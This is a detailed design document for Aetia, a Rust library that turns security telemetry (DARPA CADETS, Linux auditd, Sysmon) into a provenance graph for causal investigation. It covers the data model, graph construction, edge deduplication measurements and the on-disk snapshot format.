# Aetia v0.1 Design — Provenance Substrate for Security Telemetry

Date: 2026-08-30
Status: Design frozen. Every crate in section 3 is implemented and tested,
including three adapters — `aetia-cadets`, `aetia-auditd` and `aetia-sysmon` — the benchmark
harness and the evaluation harness. The real-dataset gates in section 10 and
Appendix C are manual, and **both have now been executed**: Appendix C's is
recorded in C.7, and section 10's ground-truth evaluation ran on 2026-12-05
against a binary from commit `0bba8b7`. It produced a figure for **1 of its 4
scenarios** — section 3.1, labelled-entity recall **7 of 7** — and reported the
other three `NOT EVALUATED`, because the attack paths they anchor on are absent
from the published trace. Section 10 records the run; section 9 states what it
does and does not establish. Section 11 lists what is deliberately deferred past
v0.1; section 12 records what a second adapter established about the model, and
Appendix D documents the third.

## 1. Purpose and Scope

Aetia is a source-agnostic provenance substrate. It converts security telemetry
into a canonical provenance graph and exposes a stable API for causal
investigation. The deliverable is infrastructure, not a detector.

The v0.1 claim is narrow and testable:

> Given a supported telemetry source, Aetia produces a reproducible provenance
> graph, answers five causal queries over it with defensible, evidence-carrying
> results, and measures its own ingestion, storage, query, and retrieval
> behaviour through a first-class benchmark harness.

### In scope for v0.1

- Canonical provenance model (nodes, edges, events), independent of any source.
- DARPA TC E3 CADETS adapter.
- Linux auditd adapter, reading the `ENRICHED` and `RAW` log formats.
- Immutable typed graph with bidirectional CSR adjacency and a versioned,
  memory-mappable on-disk snapshot format.
- Five queries: `why`, `ancestors`, `descendants`, `path`, `impact`.
- `aetia` CLI with text, JSON, and DOT output. A GraphML export of a query
  answer shipped afterwards (§13).
- `aetia-bench`: ingestion, storage, and query measurement.
- `aetia-eval`: labelled-entity recall against a transcribed ground truth,
  which is retrieval measurement over supplied inputs rather than a generated
  workload (§9).
- Fixture-driven test suite; a real CADETS E3 run and a real auditd capture as
  documented manual gates.

### Explicitly out of scope for v0.1

Recorded in section 11 as post-v0.1 checkpoints. Nothing in that list may be
introduced during v0.1 implementation without a new design pass.

## 2. Foundational Decisions

These were settled during design and are frozen.

| Decision | Choice |
|---|---|
| Language | Rust |
| Graph representation | Aetia-owned immutable typed CSR + columnar attributes |
| Persistence | Aetia-owned versioned binary snapshot, memory-mappable |
| Construction | Separate mutable builder, one-way `freeze()` |
| Storage abstraction | None. `Graph` is the public abstraction; no `GraphStore` trait |
| Query interface | Five explicit functions. No query language |
| Time semantics | Timestamped edges + time-respecting traversal (no entity versioning) |
| Datasets | DARPA TC E3 CADETS and Linux audit logs |
| Telemetry collection | None. Adapters read logs other software wrote; Aetia has no agent and no kernel hook |
| Python bindings, UI | None |
| External dependencies | No database, no graph library, no async runtime |

Rationale for the two most consequential choices:

**Immutable CSR over an embedded KV store or graph database.** The workload is
"construct once, freeze, traverse enormously". CSR adjacency makes traversal a
contiguous memory walk; a KV store turns every hop into a lookup. A graph
database would additionally invert the dependency direction — Aetia's graph
semantics are the product, and must not be expressed in another system's model.

**Time-respecting traversal over entity versioning.** One node per entity keeps
node counts proportional to the trace, while a time filter on traversal removes
the false dependencies that make unversioned provenance useless (a long-lived
process otherwise makes everything an ancestor of everything). Versioned entity
nodes are the research-exact answer and remain available as a later builder
option; they are not needed to make v0.1 defensible.

## 3. Workspace Architecture

```
aetia/
├── crates/
│   ├── aetia-model    # canonical types only; zero internal dependencies
│   ├── aetia-graph    # GraphBuilder -> freeze -> Graph, snapshot, indexes
│   ├── aetia-query    # why / ancestors / descendants / path / impact
│   ├── aetia-cadets   # DARPA TC E3 CADETS adapter
│   ├── aetia-auditd   # Linux auditd adapter
│   ├── aetia-fixtures # hand-written traces, built on demand into a temp dir
│   ├── aetia-bench    # ingest / storage / query measurement on a generated workload
│   ├── aetia-eval     # labelled-entity recall against a supplied label file
│   └── aetia-cli      # `aetia` binary, with the goldens under tests/golden/
├── bench/baselines/   # committed benchmark baselines
├── eval/              # committed label files: the transcribed ground truth and a fixture one
└── docs/
```

Dependency directions:

```
aetia-cli
 ├── aetia-bench
 │    ├── aetia-query ──▶ aetia-graph ──▶ aetia-model
 │    ├── aetia-graph
 │    └── aetia-cadets ─────────────────▶ aetia-model
 ├── aetia-eval
 │    ├── aetia-query ──▶ aetia-graph ──▶ aetia-model
 │    └── aetia-graph
 ├── aetia-query
 ├── aetia-cadets
 └── aetia-auditd ───────────────────────▶ aetia-model
```

`aetia-bench` depends directly on the public APIs of every layer it measures.
That is not leakage; separating ingestion, construction, serialization, load,
and query cost is precisely its job.

`aetia-eval` is a sibling of `aetia-bench`, not a part of it, and neither
depends on the other in production: `aetia-eval` takes `aetia-bench` as a
**dev**-dependency only, for the `contains_float` helper its determinism test
reuses. The crate that evaluates does not link the crate that benchmarks. It
reads no adapter, because its inputs are a finished snapshot and a label file.

### Enforced boundaries

1. **Every adapter depends on `aetia-model` only.** None of `aetia-cadets`,
   `aetia-auditd` and `aetia-sysmon` can name `Graph`, `GraphBuilder`, or any
   query type — none of them declares `aetia-graph` as a dependency at all. A
   source-specific concept therefore cannot reach the graph layer: it is a
   compile error, not a review habit. This is the boundary a second adapter was
   written to test; §12 is the result, and the third adapter met it unchanged.
2. **`aetia-query` uses `aetia-graph`'s public API only.** If a query needs an
   internal CSR array, a meaningful accessor must be added to `Graph`. This
   check continuously validates the "stable query API" claim.
3. **Public API rule.** Only items explicitly exported and documented as public
   API are visible across crate boundaries. CSR arrays, indexes, serialization
   internals, and construction machinery stay private.
4. **`aetia-model` holds data contracts only.** It must never accumulate
   adapter errors (`CadetsError`), an adapter's own counters (`AuditdCounts`),
   builder configuration, or CLI concerns.

### Dependency policy

`serde` / `serde_json` (interchange and fixtures), `memmap2` (snapshots),
`bytemuck` (safe zero-copy slice casts), `clap` (CLI), `thiserror` (errors),
`crc32fast` (snapshot integrity), `proptest` (dev). `rayon` is **not** part of
the architecture: the ingestion pipeline is written sequentially correct first,
and parallelism is introduced only where `aetia-bench` demonstrates it matters.

A second adapter added nothing to that list: auditd's log is line-oriented text,
so `aetia-auditd` needs `aetia-model` and the standard library only.

A third added one entry, `evtx` (with default features off), for the Sysmon
adapter, because EVTX is binary structured data and not text. The rule that
decided it is the one already operating: `aetia-cadets` takes `apache-avro` for
a binary format and `aetia-auditd` takes nothing for a text one, so a binary
structured format gets a parser and line-oriented text does not. Appendix D.1
has the alternatives rejected and the measured dependency footprint. The parser
is named in one module of one crate.

An Avro container carries its own schema, so whoever wrote the input also wrote
the type it is decoded as. `apache-avro` limits what one record may allocate and
how deep it may nest. It does not limit a schema that makes every record that
expensive, so `aetia-cadets` checks the schema once at open: nothing repeated by
a count may take zero bytes, and no single input byte may lead to more than 4,096
values and name bytes. The schema in the E3 files peaks at 217.

A container may also be compressed, so its size says little about what it holds.
Pass one therefore keeps a budget of 16 times the size of the file, and every
record spends 64 bytes of it plus the text it leaves in the graph. A file that
runs out fails the build. It is not read in part, because no genuine log gets
near the limit, and there is no good half of a file built to expand.

No graph library, no database, no async runtime.

## 4. Canonical Model (`aetia-model`)

### Identity and time

- `EntityId(u128)` — the source's own identifier (CADETS object UUIDs), or one
  the adapter synthesises where the source has none. auditd carries no entity
  identifiers at all: Appendix C.3 states how each kind is keyed and §12.3 what
  synthesising them cost.
- `NodeId(u32)` — dense index assigned at build time, in first-seen order.
- `Timestamp(i64)` — nanoseconds since the Unix epoch. Monotonicity of the
  input is not assumed; ordering is established during `freeze()`.

  All three adapters honour that unit, but a source's own resolution may be
  coarser than the unit it is stored in, and they do not agree on it. CADETS
  carries nanoseconds natively. auditd record headers carry three fractional
  digits, so an auditd timestamp is **milliseconds stored as nanoseconds** —
  exact to the millisecond and no finer. Sysmon is fixed at neither: its parser
  accepts nought to nine fractional digits and scales whatever it is given, so
  the resolution is whatever the record carried and is not a property of the
  adapter. A reader comparing graphs built by different adapters needs that,
  and it is why Appendix C scales a millisecond
  remainder by 1,000,000 rather than parsing a nanosecond field. Nanoseconds
  also overflow `i64` in the year **2262**, where milliseconds did not; the
  arithmetic is checked, so a header past that bound is reported as damage
  rather than wrapping to an instant that would precede every real event.

### Node kinds (closed enum)

| Kind | Identity | Typed attributes |
|---|---|---|
| `Process` | subject UUID; under CDM20 every UUID here is read with the host that reported it (Appendix A) | pid, ppid, cmdline, exe path, start ts |
| `File` | file object UUID | path (may be absent) |
| `NetworkEndpoint` | netflow UUID | local/remote address and port |
| `Pipe` | pipe UUID; under CDM20 also the UUID of a unix socket, or of one end of an unnamed pipe or socket pair (Appendix A) | — |
| `User` | principal UUID | uid, username |
| `Group` | gid (auditd only) | gid |
| `UnixSocket` | socket name, hashed over bytes; pathname and abstract sockets key in separate domains (auditd only) | path (the name, escaped for display; an abstract socket is shown and selected as `abstract:<name>`, so it cannot be read as a filesystem path) |

Every kind also has `host`, the machine the entity was recorded on. Under CDM20 it
comes from the record's envelope and has the name the trace's `Host` record gives;
under CDM18 every node gets it when the input names exactly one host. Under Sysmon it is
the record's `Computer` (Appendix D), and under auditd the `node=` its lines start with
(C.2). It is absent where the log does not say. Under CDM
a host has the log's id for it when no name can be used: none is given, it is empty or longer than 255 bytes, it holds a control character,
another host has it too, ignoring case, or it is another host's id.

The enum is closed deliberately. Source record types that do not map are
**dropped and counted**, never silently absorbed. `IngestReport` carries
per-kind `seen` / `mapped` / `dropped` / `malformed` counts. Unexplained gaps
in a provenance graph are worse than absent features, so drop accounting is
treated as a correctness property.

### File identity

Node identity is the **object UUID**, not the filesystem path. CADETS assigns a
new UUID when a path is re-created, and one UUID may carry several paths. Path
is therefore an **index with a many-to-many relationship** to nodes. A query
naming a path resolves to a set of nodes and explains all of them, reporting
how many matched. Collapsing them into a single node would be convenient and
false.

**A file keeps every name it was seen under,** with the time each was first seen: after a
rename, through a hard link, or where a directory is mounted twice. A hard link is read
from CDM as of format 15 and gives a `Link` edge besides, because the name alone does not
say which process made it: on E3 the 2,986 links added two names and 2,986 edges, since the
names were nearly all known from other events and the act was not known at all. `path:` and a label
file's `path` find it by any of them, whatever the time asked about. The node's `path` is
the first name. A later one is not an attribute conflict, as a second value of any other
attribute is. Two spellings of a Windows path that differ only in case are one name.

### Edge kinds — direction is causal influence

`src` influenced `dst`. `ancestors` walks incoming edges, `descendants` walks
outgoing edges. This invariant is tested and non-negotiable.

| Edge | Direction | Meaning |
|---|---|---|
| `Exec` | File → Process | image determines what the process becomes |
| `Spawn` | Process → Process | parent to child |
| `Write` | Process → File | process content into file |
| `Read` | File → Process | file content into process |
| `Create` | Process → File | existence change |
| `Delete` | Process → File | existence change |
| `Connect` | Process → NetworkEndpoint | outbound association |
| `Accept` | NetworkEndpoint → Process | inbound association |
| `Send` | Process → NetworkEndpoint | outbound data |
| `Recv` | NetworkEndpoint → Process | inbound data |
| `Mmap` | File → Process | mapped content |
| `RunsAs` | User → Process | authority |
| `RunsAsGroup` | Group → Process | authority |
| `PipeWrite` | Process → Pipe | process content into pipe |
| `PipeRead` | Pipe → Process | pipe content into process |
| `ConnectUnix` | Process → UnixSocket | outbound association over a unix socket |
| `Rename` | Process → File | the file has another name |
| `SocketWrite` | Process → UnixSocket | process content into a unix socket |
| `SocketRead` | UnixSocket → Process | unix socket content into process |
| `SocketCreate` | Process → UnixSocket | existence change |
| `AcceptUnix` | UnixSocket → Process | inbound association over a unix socket |
| `Link` | Process → File | the file has another name |
| `Signal` | Process → Process | the target was signalled |
| `ChangeAttributes` | Process → File | what may be done to the file later |

`Signal` and `ChangeAttributes` are acts rather than transfers: a signal changes
what the target does next, and a change of mode, owner or times changes what may
be done to the file later. Each is one process acting on one entity, so each has
a direction, and a question about either is a question about the target's
history. E3 holds `aue_kill` alone for the first and six calls for the second --
`aue_chmod`, `aue_fchmod`, `aue_chown`, `aue_fchown`, `aue_utimes`,
`aue_futimes` -- which is why the kind is named for what they share.

With those two read, what CDM still reports and no adapter maps carries no flow:
opens, closes, seeks, `EVENT_FCNTL`, `EVENT_EXIT`, and `EVENT_MODIFY_PROCESS`,
which is `aue_umask` in every one of E3's 363,632 and E5's 13,492,391 -- a
process changing its own default, with its own uuid as the object. Two more are
gaps by the trace's own making and not by choice. `EVENT_LOGIN` is `aue_setlogin`
in all 3,142 of E3 and 18,832 of E5, and names no object to point at.
`EVENT_FLOWS_TO` is the one type CDM defines as a flow between two objects -- the
schema marks it `Object1 -> Object2` and makes even the subject optional -- and
CADETS writes the same uuid in both, which says an object flowed to itself: all
253 in E3 and every one of the 246,646 in the first E5 file, with no call name
anywhere. A self-loop is not a path, so reading them would add edges and no
answer.

Pipe-mediated flow is representable: a process writing to a pipe is a
`PipeWrite`, a process reading from one is a `PipeRead`. There is deliberately
no `PipeCreate` — pipe creation carries no causal information the fork edge
does not already supply, so a pipe-create event is an accounted gap rather
than an edge. On CDM18 it is not a candidate severance either, for the
reason the CDM18 gate gives below.

The motivating scenario resolves under these rules without special cases:
`NetworkEndpoint -Recv-> nginx -Spawn-> sh -Spawn-> wget -Write-> /tmp/vUgefal`.
`why(/tmp/vUgefal)` walks incoming edges and terminates at the network
endpoint, which has no time-valid incoming edge. Root discovery is structural,
never a hardcoded list of "interesting" node types.

### Event

```rust
pub struct Event {
    pub ts: Timestamp,
    pub kind: EdgeKind,
    pub src: EntityRef,      // EntityId + NodeKind + attributes if first seen
    pub dst: EntityRef,
    pub source_offset: u64,  // the adapter's record locator (§4); one record per event
}
```

`source_offset` is the provenance of the provenance: whatever the adapter can
publish that finds the origin record again, and never a byte offset. CADETS uses
the record's ordinal (the Nth record of the logical trace), because Avro records
are variable-length and the container reader does not expose byte positions.
auditd uses the **audit serial**, which is what correlates the several lines of
one logical event and so is what a reader would search the log for. Each machine
counts its own, so in a log of several the host is needed beside it. Sysmon uses
the log's own **`EventRecordID`**, the record number the Windows channel stamped
on the event. That number is per file: it starts again at 1 in each `.evtx`, so
across several inputs it neither runs on continuously nor stays distinct, and
the manifest below cannot resolve it (limitations.md names the consequence).
Either way it yields an unbroken chain: query result → causal edge → canonical event →
original telemetry record. It is mandatory on every edge and must not be
compromised for space.

**An event carries one offset; an edge carries a list.** When a build
deduplicates — which `aetia build` does by default (§5) — edges identical in
`(src, dst, kind, ts)` become one edge, and
that edge keeps the `source_offset` of every event it stands for. Deduplication
was the case that tested the rule above: its whole purpose is saving space, and
the cheap way to save it is one representative offset per collapsed edge. That
was measured, not assumed, to be unaffordable. On the E3 trace every one of the
875,552 exact-duplicate groups has entirely distinct offsets, so a single
representative would have made 4.57 million telemetry records unreachable from
the graph that describes them. The rule won: **every offset is kept**, and the
saving comes from the four repeated fields instead. That E3 figure is about E3
and nothing more: **the values in an offset list are not guaranteed distinct,
and a repeated one is not a defect.** auditd's `source_offset` is the audit
serial, which identifies the logical event rather than the record, so duplicated
auditd records collapse into an edge whose list repeats a value — the case
`dedupe_equivalence.rs` builds deliberately. What the rule promises is one
offset kept per record, distinct or not; a reader who takes the 875,552 figure
for a uniqueness guarantee has generalised past it. The list is ordered by
offset ascending, not by the order the records arrived, so it must be read as a
multiset. A plain build is the same shape with every list of length one, and
`EdgeView::source_offsets()` returns the list; `source_offset()` survives as
its first element, typed
`Option<u64>` because the list it reads fails closed to empty on a rotted
offset index, and a record ordinal is the one thing this crate may not invent.

**An adapter is expected to emit ordinals that do not decrease with push
order**, and two of the three do: CADETS counts records as it reads them, and an
auditd serial rises through the log of one machine. In a log of several they do not
rise together, but an edge is always of one machine, and only the offsets within an
edge are compared. Sysmon is the exception across several
files: each file's `EventRecordID` restarts at 1, so a second input's offsets
fall back below the first's. Within one file they rise. Nothing in the graph enforces it and nothing
breaks structurally without it, but the `rec#` a renderer prints would stop
agreeing between a plain and a deduplicated build of the same trace. A
deduplicated edge names the smallest offset in its list as `rec#`, whereas on a
plain build display collapse names the earliest-*pushed* edge of the group (§7);
those are the same record only while ordinals rise with push order. An adapter
that numbered its records against that order would name a different — and
equally real — representative record in each build, and no test would notice.
That is why no golden output moved when `collapse` changed.

A CADETS trace may be several files read as one stream (§7), and then the
ordinal runs **continuously across all of them**: the first record of the second
file is numbered one past the last record of the first, not zero. The model does
not widen to carry a file index. `source_offset` stays a `u64`, because packing
a `(file, ordinal)` pair into it would be a hidden structure every consumer must
know, the same instinct that refuses a generic attribute map below. What keeps
the chain unbroken is the **input manifest** the snapshot carries (§5): an
ordinal is resolved back to a file and an ordinal within that file by walking
the manifest and subtracting each input's record count. Without the manifest the
chain would depend on knowledge that lives in the operator's shell history, so a
snapshot records its own inputs. `IngestReport::resolve_offset` performs the
walk; no command prints the resolved file yet.

There is **no generic attribute map**. A `HashMap<String, Value>` would be the
back door through which source-specific fields reach queries, defeating the
model boundary. A new field requires an explicit field and a deliberate
decision.

### Source contract

```rust
pub trait Source {
    type Events<'a>: Iterator<Item = Result<Event, SourceError>> where Self: 'a;
    fn name(&self) -> &'static str;
    fn events(&mut self) -> Self::Events<'_>;
    fn severed(&self) -> impl Iterator<Item = (Attribution, &'static str)>;
    fn fidelity(&self) -> Result<Fidelity, FidelityError>;
}
```

`severed` names the entities with a side the log never records, each with a
reason. Nothing was dropped there, so no drop could name them. It and `fidelity`
have no default body, because an adapter that never considered either would answer
that nothing is missing.

A generic associated type keeps dispatch static and avoids `Box<dyn Iterator>`
inside the model crate. The CLI selects the concrete adapter from `--source`.

`SourceError` carries only source-agnostic shapes: `Io`,
`Malformed { offset, reason }`,
`UnsupportedRecord { kind, touched: Vec<Attribution> }`, and
`Void(VoidRead { input, reason })`. `touched` names the entities the dropped
record would have joined; empty means the adapter cannot say, and that
degradation is what keeps this contract a reusable seam rather than a
CADETS-shaped hole. §12.4 reports what a second adapter did to that claim.
`Void` is not per-record damage: it says the read's records cannot be trusted,
so it is reported by failing construction and `events` never yields it.

## 5. Ingestion, Construction, and Storage (`aetia-graph`)

```
Source ──streaming──▶ GraphBuilder ──freeze()──▶ Graph ──▶ snapshot ──mmap──▶ queries
```

### Stage 1 — Ingest (streaming)

The `Source` iterator feeds `GraphBuilder::push(Event)` one event at a time, so
the construction side never holds the input and its memory grows only with the
graph. Whether the *adapter* holds the input is the adapter's own choice and is
stated per adapter: `aetia-cadets` streams through a `BufReader` and never holds
the file, while `aetia-auditd` reads the whole file into a `String` before
iterating (Appendix C states the ceiling and why), unless it is asked to
follow or is handed a stream. A malformed record is counted and skipped;
`--strict` promotes it to a fatal error for CI use.

The auditd adapter reads its lines through one of three readers: the resident
string above; under `--follow`, a reader over a file still being written; or,
when the input is `-`, a reader over a stream pushed to stdin.
The follow reader stops at the first of five reasons, rendered `limit`,
`idle`, `rotation`, `error` and `unframed`, and every one of them marks the
snapshot a truncated read. `unframed` is the memory bound: more than
`MAX_UNFRAMED` bytes held with no line terminator, checked only after a
newline search has failed over the whole buffer, so a line of exactly that
length still frames rather than being discarded. It yields a line only once its newline has arrived. `None`
from it means no further line will arrive, never "not yet", and that is why
`Grouper::finish` runs on every exit path: the last open group of each machine
is closed rather than lost.

The stream reader reads blocking until the stream ends, with no idle timeout,
thread or poll. It does not share the follow reader's framing, because that
framing exists to answer a question a blocking reader never has to ask: has
this line finished arriving? A poll cannot tell *not yet* from *never*, while a
blocking read that reaches the end of its stream knows no further byte can
come. So the two differ on an unterminated final record. The follow reader
discards it as a write in progress; the stream reader yields it, as
`str::lines` already does on the resident path, so file and pipe agree on that
record; `limitations.md` gives three places where they still differ. A stream
stops for one of four reasons, rendered `eof`, `limit`, `error` and `unframed`.
`eof` is the only one that leaves the read complete; the other three mark the
snapshot a truncated read. A stream cannot be read twice, so a second pass is
refused, which costs auditd nothing because its build makes one.

CADETS has no follow reader and takes no stream, because its pass one must see
every input before pass two maps any event. What a follow or a stream does and
does not cover is in `limitations.md`.

`aetia-cadets` accepts several input files and reads them as one logical
stream. Its pass one indexes entities across **every** input before pass two
maps any event, so an event in a later file resolves an entity defined in an
earlier one; read file by file instead, each boundary would manufacture
`never defined` drops, which Appendix A classes as damage, and would sever the
causal chain at every cut. `aetia-auditd` reads one log.

### Stage 2 — Build (mutable, construction-optimized)

```
GraphBuilder
├── ids:     HashMap<EntityId, NodeId>   // interning, first-seen wins
├── nodes:   Vec<NodeRecord>             // kind + attributes
├── edges:   Vec<EdgeRecord>             // flat, unsorted, append-only
└── strings: StringInterner              // paths, cmdlines, usernames
```

No adjacency is maintained during construction. CSR is excellent for traversal
and unusable for mutation; the two-phase split exists so neither structure has
to compromise.

An edge referencing an unseen entity creates that node immediately with unknown
attributes. Later events fill them in: first-seen non-empty value wins, and
conflicting values are counted in the report.

**Determinism of identifier assignment.** `NodeId` and `StringId` are assigned
in first-seen input order. Serialization walks the interner's stable vector,
never a hash map's iteration order. Violating this silently destroys snapshot
reproducibility, so it is stated as an invariant and property-tested.

### Stage 3 — Freeze

`freeze()` is the one-way transition from construction to query
representation.

1. Compute `permutation_out`, a deterministic ordering of edge indices by
   `(src, ts, dst, kind)`; build `out_offsets[node_count + 1]` and
   `out_edges[]`.
2. Compute `permutation_in`, ordered by `(dst, ts, src, kind)`; build
   `in_offsets[]` and `in_edges[]`.
3. Both adjacency lists are therefore **sorted by timestamp within each node**,
   which makes the time bound in section 6 a binary search rather than a
   neighbour scan. This is the reason the time model is affordable.
4. Node attributes become columnar arrays (`kind[]`, `ts[]`, `path_ref[]`,
   `pid[]`, and so on).
5. Indexes are built: `path → [NodeId]` (many-to-many), `pid → [NodeId]`,
   `EntityId → NodeId`.

**The edge table is stored once.** CSR arrays hold edge indices into it; edge
records are never physically duplicated or re-sorted into a second copy. The
canonical edge columns are `edge_src[]`, `edge_dst[]`, `edge_kind[]` and
`edge_ts[]`, beside a CSR-shaped side table for provenance: `edge_offset_start[]`,
one start index per edge plus a trailing total, and a flat `edge_offset[]`. Edge
`i` owns `edge_offset[edge_offset_start[i] .. edge_offset_start[i + 1]]`, the
same shape the adjacency already uses. A plain build writes every list with
length one, so there is one reader and one code path whether or not the build
collapsed anything. It is read with the same defence the adjacency gets: `open`
pins the section's length to `edge_count + 1` and compares the last start entry
against `edge_offset`'s element count in constant time, which leaves the
interior entries unvalidated, so the accessor checks the bounds it is handed and
returns an empty list rather than slicing with a rotted value. Scanning every
entry at open would make opening O(edges), which `inspect` is specified not to
be; failing closed at use costs two comparisons on a path that was already
indexing.

**Collapse happens here, and only when it is asked for.** `GraphBuilder::dedupe_edges`
makes `freeze()` group edges by `(src, dst, kind, ts)`,
emit one row per group, and gather the group's offsets in ascending order into
its list. The builder, the adapters, the `Source` trait and the canonical model
are untouched; `freeze()` is the one place that sees the whole edge set. The
adjacency is built from the emitted rows, so a traversal visits one edge where
it used to visit the group.

**Asking is the library caller's job, and the default is the CLI's.**
`dedupe_edges` is called only when something calls it; nothing in `aetia-graph`
decides to. `build(inputs, out, kind, strict, limit, schema, dedupe: bool)`
keeps its explicit `dedupe` parameter and **its meaning has not changed**: the
signature did not move and no existing call site was touched, so every one of
the many that pass an explicit bool still says what it said, and none silently
inverted. What moved is clap's default: `aetia build` passes `true` unless
`--no-dedupe` was given (§7). This is deliberate. A library carrying a default
policy makes every caller's behaviour depend on a decision taken elsewhere, and
the parameter is the one place the fact is already stated per build. A default
belongs in the CLI, because the CLI is what a person types.

`edge_src` and `edge_dst` are retained even though CSR position implies the
source node. They make `get_edge(id)` O(1), keep the edge table
self-describing, and make validation, debugging, and future indexes far
simpler. Storage is not the binding constraint.

**Freeze invariant.** After `freeze()` succeeds, the resulting `Graph` is
immutable: all identifiers, indexes, adjacency lists, and serialized
representations are stable for the lifetime of that graph. `GraphBuilder` is
**not queryable** — the builder builds, the frozen graph answers questions. Two
semantic implementations of the same query must never exist.

**Reproducibility.** All sort keys are total and all identifier assignment is
input-ordered, therefore identical input bytes produce a byte-identical
snapshot. Reproducibility is verified by hash comparison, not by inspection.

### Duplicate edges

Repeated telemetry (a `Read` fired forty thousand times on one descriptor)
produces forty thousand edges, and their ratio is reported. That volume is the
honest baseline any future reduction technique must beat; merging it away in
v0.1 would erase the very measurement the project exists to produce.

Two different things repeat, and only one of them may be collapsed.

- **Edges identical in all four of `(src, dst, kind, ts)`** admit exactly the
  same paths under a time-respecting walk, because the walk's only input from an
  edge is its endpoints, its kind and its timestamp. `aetia build` **collapses
  these by default**: they become one edge carrying every one of their
  `source_offset`s. Nothing is discarded: no record, no timestamp, no edge kind.
- **Edges sharing only `(src, dst, kind)`** differ in time and are **never
  merged**, with or without a flag. Collapsing them needs a decision about
  which timestamp survives, and a wrong answer manufactures a false dependency,
  the failure the `false-dependency` fixture exists to catch. The forty thousand
  `Read`s above are this case: they differ in time, so they are still forty
  thousand edges after the collapse.

**The default collapses, and the baseline survives it.** `aetia build`
deduplicates unless `--no-dedupe` is given (§7). `duplicate_edges` keeps its
meaning and its value either way: it counts edges that repeat an earlier
`(src, dst, kind)`, it is computed from the edges **as ingested** — before the
collapse — and no flag moves it. So the baseline above survives for anything
that wants to beat it, and it survives where it is read: `inspect` prints it
beside the edge count, and the build summary's `EDGES DEDUPLICATED` line says
that it was counted first and may therefore exceed the edge count. What the
collapse changes is the edge count and the snapshot size, not that measurement.
And `--no-dedupe` reproduces the pre-collapse graph from the same inputs, which
is what keeps the baseline **reproducible rather than historical**: the volume a
future technique must beat is one flag away, not a figure in an old table.

**The argument against defaulting, stated rather than buried.** A default that
collapses means a bare `aetia build` no longer shows that volume in its
stored-edge count, and this section calls kept duplicates the honest baseline.
What is lost is the figure's **visibility** by default, not the figure: it is
still counted, still printed beside the count it now inverts, and still
reproducible as a graph via `--no-dedupe`. §4's evidence chain is untouched
because every offset is kept. The saving is large, measured, and recoverable
with one flag, so the trade is taken — but it is a trade, and a reader who finds
`duplicate_edges` larger than `edges` is meeting its cost, not a broken counter.

**Measured on the E3 trace.** Both forms were built from the three CADETS
parts (the §10 trace, 13,911,713 records) with the binary at commit `55ed477`
(format 6), and the results below are measurements, not estimates. They are
byte-identical to the first measurement, taken at `22df86f` under format 5,
because sections are laid out at `next_multiple_of(64)` and the 280- and
288-byte report blocks both occupy 320 (see below). The columns are the two
configurations, not the two command lines: `55ed477` predates the default, where
the left column was a bare `aetia build` and the right one needed `--dedupe`.
Today the right column is the bare command and the left one needs
`--no-dedupe`. That change of default moved no figure. The created-pipe fix
(§6) later moved roots and severed frontiers, which the dated row records.

| | plain (`--no-dedupe`) | deduplicated (default) |
|---|---|---|
| edges | 6,336,441 | 1,761,817 |
| snapshot size (format 6) | 292,535,536 bytes | 159,871,472 bytes |
| `duplicate_edges` | 5,104,753 | 5,104,753 |
| `why path:/tmp/vUgefal`: nodes / roots / severed frontiers | 7,296 / 1,105 / 11 | 7,296 / 1,105 / 11 |
| ^ as of 2026-12-25 | 7,296 / 1,116 / 0 (inferred, not measured) | 7,296 / 1,116 / 0 |
| ^ after 0.7.0, before messages were linked, both measured | 7,296 / 274 / 3,112 | 7,296 / 274 / 3,112 |
| ^ in 0.8.0, once messages were linked, both measured | 21,327 / 316 / 4,230 | 21,327 / 316 / 4,230 |
| `why path:/tmp/vUgefal`: edges in the closure | 280,584 | 104,110 |
| ^ after 0.7.0, before messages were linked | 274,216 | 100,204 |
| ^ in 0.8.0, once messages were linked | 652,758 | 245,430 |
| `why path:/tmp/vUgefal`: offsets across those edges | 280,584 | 280,584 |

The removed edges are 72.2% of the total, exactly the exact-duplicate share
measured beforehand: 4,574,624 edges repeat all four fields, 530,129 share a
triple but differ in time and stay, and 100% of the 875,552 exact-duplicate
groups have entirely distinct `source_offset` values, which is why the offsets
are kept. The deduplicated snapshot is 45.4% smaller than the format 5 plain
one and 40.2% smaller than the 267,189,680-byte format 4 snapshot the §10 gate
recorded; format 5 itself costs a plain build 4 bytes per edge (25.3 MB here)
for the offset start index. The nodes, roots, severed frontiers and the edge
multiset by `(src, dst, kind, ts)` of the two `why` answers are identical, and
so is the sorted list of every `source_offset`; the closure is 280,584 records
reached through 104,110 edges instead of 280,584. `duplicate_edges` is the same
5,104,753 in both, the baseline surviving as stated above. Both answers were
`complete: false` for the eleven severed frontiers §10 describes, which was a
property of the adapter as it then stood and not of the collapse.

The figures come from a single build of each form on one machine; sizes are
deterministic for a given binary and input, and no timing is claimed.

**Re-measured at format 6 and unchanged.** Version 6 appended `deduped` to
`ReportBlock`, taking it from 280 to 288 bytes, so the obvious expectation is
that both snapshots grew by eight. They did not: the whole table above
reproduces byte for byte at commit `55ed477`, including both sizes. Section
bodies are padded to `SECTION_ALIGN`, 64 bytes, and 280 and 288 round up to the
same 320, so this bump costs nothing on disk. The figure it does move is
`section_bytes.60`, which is what the benchmark baseline compares and why §9's
baseline needed re-blessing. `docs/e3-run.md` carries the format 6 measurement
against the commit that produced it, as §10 requires, and `README.md`
summarises it.

**Format 7 does not disturb the table either, by the same arithmetic.** The
three fidelity counters took `ReportBlock` from 288 to 312, and 312 pads up to
the same 320 that 280 and 288 did, so the argument above carries without
re-measuring: nothing in the table is restated as measured at format 7, and the
figures stand against the format 6 commit that produced them. `section_bytes.60`
moves again, from 288 to 312, which is why §9's baseline needed re-blessing a
second time.

### Stage 4 — Snapshot

```
Header:
  magic          "AETIA\x00\x00\x00"   (8 bytes, fixed; carries no version)
  format_version u32
  flags          u32
  node_count     u64
  edge_count     u64
  section_count  u32

Section table (one entry per section):
  id, offset u64, len u64, elem_count u64, crc32 u32

Sections (each 64-byte aligned):
  node_kind, node_ts, node_path_ref, node_pid, ...
  edge_src, edge_dst, edge_kind, edge_ts
  edge_offset_start, edge_offset   (the offset CSR: section ids 25 and 24)
  out_offsets, out_edges, in_offsets, in_edges
  string_blob, string_table
  ingest_report            (typed binary, see below)
  node_severed, severed_node, severed_reason   (the severance sections)
  manifest                 (one ManifestEntry per input, section id 80)
  attr_conflict            (one AttrConflictEntry per sampled attribute conflict, 12-byte rows, section id 90)
  node_host                (one string id per node, section id 17)
  host                     (one HostEntry per host, its name and number of nodes, 16-byte rows, section id 91)
  file_name                (one NameEntry per name of each file that had several, 16-byte rows, section id 92)
```

